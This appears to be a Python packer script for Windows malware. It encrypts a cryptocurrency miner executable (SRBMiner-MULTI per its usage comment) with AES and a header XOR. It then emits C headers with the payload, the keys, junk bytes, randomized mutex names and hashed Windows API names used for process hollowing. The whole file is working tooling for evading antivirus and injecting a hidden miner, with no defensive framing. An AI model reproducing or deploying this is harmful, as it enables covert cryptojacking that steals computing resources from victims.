#!/usr/bin/env python3
# python tools/pack1.py SRBMiner-MULTI.exe src/payload.h src/poly.h
import sys, os, hashlib, random, string
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

src, ph, yh = sys.argv[1:4]
pe = bytearray(open(src, "rb").read())
sha = hashlib.sha256(bytes(pe)).digest()

HDR = min(4096, len(pe))
k2 = os.urandom(32)
for i in range(HDR):
    pe[i] ^= k2[i & 31] ^ ((i * 31 + 7) & 0xFF)

k1, iv1 = os.urandom(32), os.urandom(16)
ct = AES.new(k1, AES.MODE_CBC, iv1).encrypt(pad(bytes(pe), 16))

def ba(n, b): return f"static const unsigned char {n}[] = {{{','.join(f'0x{x:02X}' for x in b)}}};\n"
def wstr(n, s):
    v = [ord(c) for c in s] + [0]
    return f"static const wchar_t {n}[] = {{{','.join(str(x) for x in v)}}};\n"
def fnv(s):
    h = 2166136261
    for c in s.encode():
        h = ((h ^ c) * 16777619) & 0xFFFFFFFF
    return h

APIS = ["VirtualAllocEx","VirtualFreeEx","WriteProcessMemory","CreateProcessW",
        "GetThreadContext","SetThreadContext","ResumeThread","TerminateProcess",
        "NtQueryInformationProcess","NtUnmapViewOfSection","NtReadVirtualMemory",
        "BCryptOpenAlgorithmProvider","BCryptGenerateSymmetricKey","BCryptDecrypt",
        "BCryptDestroyKey","BCryptCloseAlgorithmProvider"]

junk = os.urandom(random.randint(512, 2048))
tag = "".join(random.choice("abcdef0123456789") for _ in range(8))
order = list(range(5)); random.shuffle(order)

with open(ph, "w") as f:
    f.write("#pragma once\n")
    f.write(ba("g_payload", ct))

with open(yh, "w") as f:
    f.write("#pragma once\n")
    f.write(f"#define RAW_SIZE {len(pe)}u\n#define HDR_LEN {HDR}u\n#define JUNK_SIZE {len(junk)}u\n")
    f.write(f'#define BUILD_TAG "{tag}"\n')
    f.write(ba("g_key1", k1)); f.write(ba("g_iv1", iv1)); f.write(ba("g_key2", k2))
    f.write(ba("g_sha", sha)); f.write(ba("g_junk", junk))
    f.write("static const unsigned char g_order[5] = {%s};\n" % ",".join(map(str, order)))
    r = lambda n: "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))
    f.write(wstr("MTX",   "WB" + r(8)))
    f.write(wstr("MTX_G", "WB" + r(8)))
    f.write(wstr("EVT",   "Local\\WB" + r(10)))
    f.write(wstr("MTX_S", "WB" + r(8)))
    for a in APIS:
        f.write(f"#define H_{a} 0x{fnv(a):08X}u\n")
print(f"packed {len(pe)} -> {len(ct)}, tag {tag}")